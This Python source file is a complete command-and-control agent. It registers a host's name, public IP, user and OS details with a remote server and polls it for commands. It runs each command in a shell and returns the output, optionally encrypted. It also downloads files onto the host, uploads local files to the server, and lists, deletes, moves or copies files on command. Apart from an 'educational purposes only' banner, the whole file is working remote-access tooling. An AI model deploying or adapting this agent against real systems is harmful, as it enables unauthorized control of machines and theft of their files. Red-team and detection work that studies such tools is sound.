#!/usr/bin/env python3
"""
C2 Agent Client - Professional Command & Control Agent
Connects to the C2 server and executes commands
"""

import os
import sys
import time
import json
import uuid
import platform
import subprocess
import requests
import socket
from datetime import datetime
from config import AgentConfig, t
try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    import base64
except ImportError:
    print("[!] cryptography library not found. Running without E2E encryption.")
    AESGCM = None

class C2Agent:
    def __init__(self, server_url=None, agent_uuid=None, encryption_key=None):
        """
        Initialize C2 Agent
        """
        # Load from config if not provided
        self.server_url = (server_url or AgentConfig.SERVER_URL).rstrip('/')
        self.agent_uuid = agent_uuid or AgentConfig.AGENT_UUID or str(uuid.uuid4())
        self.heartbeat_interval = AgentConfig.HEARTBEAT_INTERVAL
        self.registered = False
        
        # Encryption
        self.encryption_key = encryption_key or AgentConfig.load_from_file() or os.getenv("C2_ENCRYPTION_KEY")
        # Re-check AgentConfig after load_from_file possibly called elsewhere or handle it ಇಲ್ಲಿ
        # Actually, let's just use the provided encryption_key if any, else env
        if not encryption_key:
            encryption_key = os.getenv("C2_ENCRYPTION_KEY")

        self.aesgcm = None
        if encryption_key and AESGCM:
            try:
                # Key must be 16, 24, or 32 bytes
                key_bytes = base64.b64decode(encryption_key)
                print(f"[i] Encryption key loaded ({len(key_bytes)} bytes)")
                self.aesgcm = AESGCM(key_bytes)
                print(f"[✓] E2E Encryption enabled (AES-GCM)")
            except Exception as e:
                print(f"[!] Encryption Initialization Error: {e}")
                print(f"[!] Key was: {encryption_key[:5]}...{encryption_key[-5:]}")
        else:
            if not encryption_key:
                print("[!] C2_ENCRYPTION_KEY not set. Running without E2E encryption.")
            if not AESGCM:
                print("[!] cryptography library missing. Running without E2E encryption.")
        
        # Agent information
        self.hostname = platform.node()
        self.platform = f"{platform.system()} {platform.release()}"
        self.architecture = platform.machine()
        
    def get_public_ip(self):
        """Try to get the public IP address"""
        try:
            response = requests.get('https://api.ipify.org?format=json', timeout=5)
            if response.status_code == 200:
                return response.json().get('ip')
        except Exception:
            pass
        return None

    def get_metadata(self):
        """Collect system metadata"""
        try:
            return {
                'cpu': platform.processor() or 'Unknown',
                'python_version': platform.python_version(),
                'user': os.getenv('USERNAME') or os.getenv('USER') or 'Unknown',
                'os_version': platform.version(),
                'internal_ip': socket.gethostbyname(socket.gethostname()) if hasattr(socket, 'gethostbyname') else 'Unknown'
            }
        except Exception as e:
            return {'error': str(e)}
    
    def _persist_uuid(self, env_file='.env'):
        """Save the agent UUID to the .env file so it survives restarts."""
        try:
            lines = []
            if os.path.exists(env_file):
                with open(env_file, 'r') as f:
                    lines = f.readlines()

            uuid_line = f'C2_AGENT_UUID={self.agent_uuid}\n'
            for i, line in enumerate(lines):
                if line.startswith('C2_AGENT_UUID='):
                    lines[i] = uuid_line
                    break
            else:
                lines.append(uuid_line)

            with open(env_file, 'w') as f:
                f.writelines(lines)
        except Exception as e:
            print(f"[!] Could not persist UUID to {env_file}: {e}")

    def register(self):
        """Register agent with C2 server"""
        try:
            payload = {
                'uuid': self.agent_uuid,
                'hostname': self.hostname,
                'ip_address': self.get_public_ip(),
                'platform': self.platform,
                'architecture': self.architecture,
                'metadata': self.get_metadata(),
            }

            response = requests.post(
                f"{self.server_url}/api/c2/agents/register",
                json=payload,
                timeout=10
            )

            if response.status_code == 200:
                data = response.json()
                # Server may return a UUID (e.g. if it was assigned server-side)
                server_uuid = data.get('agent', {}).get('uuid')
                if server_uuid:
                    self.agent_uuid = server_uuid
                self.registered = True
                # Persist UUID so the next run reconnects to the same agent record
                self._persist_uuid()
                print(f"[✓] Agent registered successfully")
                print(f"[i] UUID: {self.agent_uuid}")
                print(f"[i] Hostname: {self.hostname}")
                print(f"[i] Platform: {self.platform}")
                return True
            else:
                print(f"[✗] Registration failed: {response.status_code}")
                print(f"[i] Response: {response.text}")
                return False

        except Exception as e:
            print(f"[✗] Registration error: {e}")
            return False
    
    def heartbeat(self):
        """Send heartbeat and get pending commands"""
        try:
            response = requests.post(
                f"{self.server_url}/api/c2/agents/{self.agent_uuid}/heartbeat",
                timeout=10
            )
            
            if response.status_code == 200:
                data = response.json()
                commands = data.get('commands', [])
                
                # Decrypt commands if encryption is enabled
                if commands:
                    for cmd in commands:
                        is_enc = cmd.get('is_encrypted')
                        # Handle potential 1/0 or "1"/"0" from server
                        is_enc = str(is_enc).lower() in ('true', '1', 'yes')
                        
                        if is_enc:
                            if not self.aesgcm:
                                print(f"[!] Received encrypted command {cmd['id']} but encryption is not configured!")
                                cmd['command'] = f"Error: Encryption not configured on agent."
                                continue
                                
                            try:
                                # Data is base64(iv + ciphertext + tag)
                                data = base64.b64decode(cmd['command'])
                                iv = data[:12]
                                ciphertext = data[12:]
                                decrypted = self.aesgcm.decrypt(iv, ciphertext, None).decode()
                                cmd['command'] = decrypted
                                print(f"[✓] Decrypted command {cmd['id']}")
                            except Exception as e:
                                print(f"[!] Failed to decrypt command {cmd['id']}: {e}")
                                cmd['command'] = f"Decryption Error: {e}"
                
                if commands:
                    print(f"[i] Received {len(commands)} pending command(s)")
                    
                return commands
            else:
                print(f"[!] Heartbeat failed: {response.status_code}")
                return []
                
        except Exception as e:
            print(f"[!] Heartbeat error: {e}")
            return []
    
    def execute_command(self, command_text):
        """Execute a shell command"""
        if command_text.startswith("Decryption Error"):
            return {'output': command_text, 'status': 'failed'}
            
        try:
            print(f"[>] Executing: {command_text}")
            
            # Execute command
            result = subprocess.run(
                command_text,
                shell=True,
                capture_output=True,
                text=True,
                timeout=30
            )
            
            output = result.stdout + result.stderr
            status = 'executed' if result.returncode == 0 else 'failed'
            
            print(f"[✓] Command {status}")
            
            return {
                'output': output or 'Command executed with no output',
                'status': status
            }
            
        except subprocess.TimeoutExpired:
            return {
                'output': 'Command execution timed out (30s)',
                'status': 'failed'
            }
        except Exception as e:
            return {
                'output': f'Error executing command: {str(e)}',
                'status': 'failed'
            }
    
    def submit_result(self, command_id, output, status):
        """Submit command execution result to server"""
        try:
            # Encrypt output if encryption is enabled
            is_encrypted = False
            if self.aesgcm:
                try:
                    iv = os.urandom(12)
                    ciphertext = self.aesgcm.encrypt(iv, output.encode(), None)
                    # Payload is base64(iv + ciphertext + tag)
                    output = base64.b64encode(iv + ciphertext).decode()
                    is_encrypted = True
                except Exception as e:
                    print(f"[!] Failed to encrypt result: {e}")
            
            payload = {
                'output': output,
                'status': status,
                'is_encrypted': is_encrypted
            }
            
            response = requests.post(
                f"{self.server_url}/api/c2/agents/{self.agent_uuid}/commands/{command_id}/result",
                json=payload,
                timeout=10
            )
            
            if response.status_code == 200:
                print(f"[✓] Result submitted for command {command_id}")
                return True
            else:
                print(f"[!] Failed to submit result: {response.status_code}")
                return False
                
        except Exception as e:
            print(f"[!] Error submitting result: {e}")
            return False

    def download_file(self, file_uuid, local_name):
        """Download a file from the server"""
        try:
            print(f"[>] Downloading file: {local_name} ({file_uuid})")
            
            response = requests.get(
                f"{self.server_url}/api/c2/files/download/{file_uuid}",
                stream=True,
                timeout=30
            )
            
            if response.status_code == 200:
                with open(local_name, 'wb') as f:
                    for chunk in response.iter_content(chunk_size=8192):
                        f.write(chunk)
                print(f"[✓] File downloaded: {local_name}")
                return True, f"File downloaded successfully to {local_name}"
            else:
                print(f"[✗] Failed to download file: {response.status_code}")
                return False, f"Failed to download file (HTTP {response.status_code})"
        except Exception as e:
            print(f"[!] Download error: {e}")
            return False, f"Download error: {str(e)}"

    def upload_file(self, command_id, local_path):
        """Upload a file to the server"""
        try:
            if not os.path.exists(local_path):
                return False, f"File not found: {local_path}"

            print(f"[>] Uploading file: {local_path}")
            
            with open(local_path, 'rb') as f:
                files = {'file': f}
                data = {'command_id': command_id}
                
                response = requests.post(
                    f"{self.server_url}/api/c2/agents/{self.agent_uuid}/files/upload",
                    files=files,
                    data=data,
                    timeout=60 # Larger timeout for uploads
                )
            
            if response.status_code == 200:
                print(f"[✓] File uploaded: {local_path}")
                return True, f"File {local_path} uploaded successfully"
            else:
                print(f"[✗] Failed to upload file: {response.status_code}")
                return False, f"Failed to upload file (HTTP {response.status_code})"
        except Exception as e:
            print(f"[!] Upload error: {e}")
            return False, f"Upload error: {str(e)}"
    
    def fs_list(self, path):
        """List directory contents as JSON"""
        try:
            if not path or path == ".":
                path = os.getcwd()
            
            items = []
            for item in os.listdir(path):
                full_path = os.path.join(path, item)
                is_dir = os.path.isdir(full_path)
                try:
                    stat = os.stat(full_path)
                    items.append({
                        'name': item,
                        'is_dir': is_dir,
                        'size': stat.st_size if not is_dir else 0,
                        'modified': stat.st_mtime,
                    })
                except Exception:
                    items.append({
                        'name': item,
                        'is_dir': is_dir,
                        'size': 0,
                        'modified': 0,
                    })
            
            return True, json.dumps({
                'path': os.path.abspath(path),
                'items': items
            })
        except Exception as e:
            return False, str(e)

    def fs_action(self, action, args):
        """Execute a file system action (delete, move, etc)"""
        try:
            if action == "DELETE":
                path = args[0]
                if os.path.isdir(path):
                    import shutil
                    shutil.rmtree(path)
                else:
                    os.remove(path)
                return True, f"Deleted {path}"
            
            elif action == "MOVE":
                src, dst = args[0], args[1]
                import shutil
                shutil.move(src, dst)
                return True, f"Moved {src} to {dst}"
            
            elif action == "COPY":
                src, dst = args[0], args[1]
                import shutil
                if os.path.isdir(src):
                    shutil.copytree(src, dst)
                else:
                    shutil.copy2(src, dst)
                return True, f"Copied {src} to {dst}"
            
            elif action == "MKDIR":
                path = args[0]
                os.makedirs(path, exist_ok=True)
                return True, f"Created directory {path}"
                
            return False, f"Unknown FS action: {action}"
        except Exception as e:
            return False, str(e)
    
    def run(self):
        """Main agent loop"""
        print("=" * 60)
        print("C2 Agent - Educational purposes only!")
        print("=" * 60)
        print(f"[i] Server: {self.server_url}")
        print(f"[i] Starting agent...")
        print()
        
        # Register with server
        if not self.register():
            print("[✗] Failed to register. Exiting.")
            return
        
        print()
        print("[i] Agent is now active. Press Ctrl+C to stop.")
        print("-" * 60)
        
        try:
            while True:
                # Send heartbeat and get commands
                commands = self.heartbeat()
                
                # Execute each command
                for cmd in commands:
                    command_id = cmd['id']
                    command_text = cmd['command'].strip()
                    parts = command_text.split(' ')
                    base_cmd = parts[0]
                    
                    # Specialized command handling
                    if base_cmd == "DOWNLOAD_FILE":
                        # Format: DOWNLOAD_FILE [file_uuid] [local_name]
                        if len(parts) >= 3:
                            file_uuid = parts[1]
                            local_name = parts[2]
                            success, message = self.download_file(file_uuid, local_name)
                            self.submit_result(command_id, message, 'executed' if success else 'failed')
                        else:
                            self.submit_result(command_id, "Malformed DOWNLOAD_FILE command", 'failed')
                    
                    elif base_cmd == "UPLOAD_FILE":
                        # Format: UPLOAD_FILE [local_path]
                        if len(parts) >= 2:
                            local_path = command_text.split(' ', 1)[1]
                            print(f"[>] Action: UPLOAD_FILE {local_path}")
                            success, message = self.upload_file(command_id, local_path)
                            if not success:
                                self.submit_result(command_id, message, 'failed')
                        else:
                            self.submit_result(command_id, "Malformed UPLOAD_FILE command", 'failed')
                            
                    elif base_cmd == "FS_LIST":
                        # Format: FS_LIST [path]
                        path = command_text.split(' ', 1)[1] if len(parts) > 1 else "."
                        print(f"[>] Action: FS_LIST {path}")
                        success, result = self.fs_list(path)
                        self.submit_result(command_id, result, 'executed' if success else 'failed')

                    elif base_cmd.startswith("FS_"):
                        # Format: FS_[ACTION] [args...]
                        action = base_cmd[3:] # Get ACTION (DELETE, MOVE, etc)
                        args = parts[1:]
                        print(f"[>] Action: FS_{action} {' '.join(args)}")
                        success, result = self.fs_action(action, args)
                        self.submit_result(command_id, result, 'executed' if success else 'failed')
                    else:
                        # Standard shell command
                        result = self.execute_command(command_text)
                        
                        # Submit result
                        self.submit_result(
                            command_id,
                            result['output'],
                            result['status']
                        )
                    
                    print()
                
                # Wait before next heartbeat
                time.sleep(self.heartbeat_interval)
                
        except KeyboardInterrupt:
            print("\n")
            print("[i] Agent stopped by user")
            print("=" * 60)


def main():
    """Main entry point"""
    # Load .env FIRST so all os.getenv() calls below pick up the saved values
    AgentConfig.load_from_file('.env')

    SERVER_URL     = os.getenv("C2_SERVER_URL")
    ENCRYPTION_KEY = os.getenv("C2_ENCRYPTION_KEY")
    # Read UUID AFTER load_from_file — AgentConfig.AGENT_UUID is a stale class-level
    # attribute evaluated at import time, so we must use os.getenv directly here.
    AGENT_UUID     = os.getenv("C2_AGENT_UUID")

    # CLI argument overrides the server URL
    if len(sys.argv) > 1:
        SERVER_URL = sys.argv[1]

    agent = C2Agent(SERVER_URL, agent_uuid=AGENT_UUID, encryption_key=ENCRYPTION_KEY)
    agent.run()


if __name__ == "__main__":
    main()
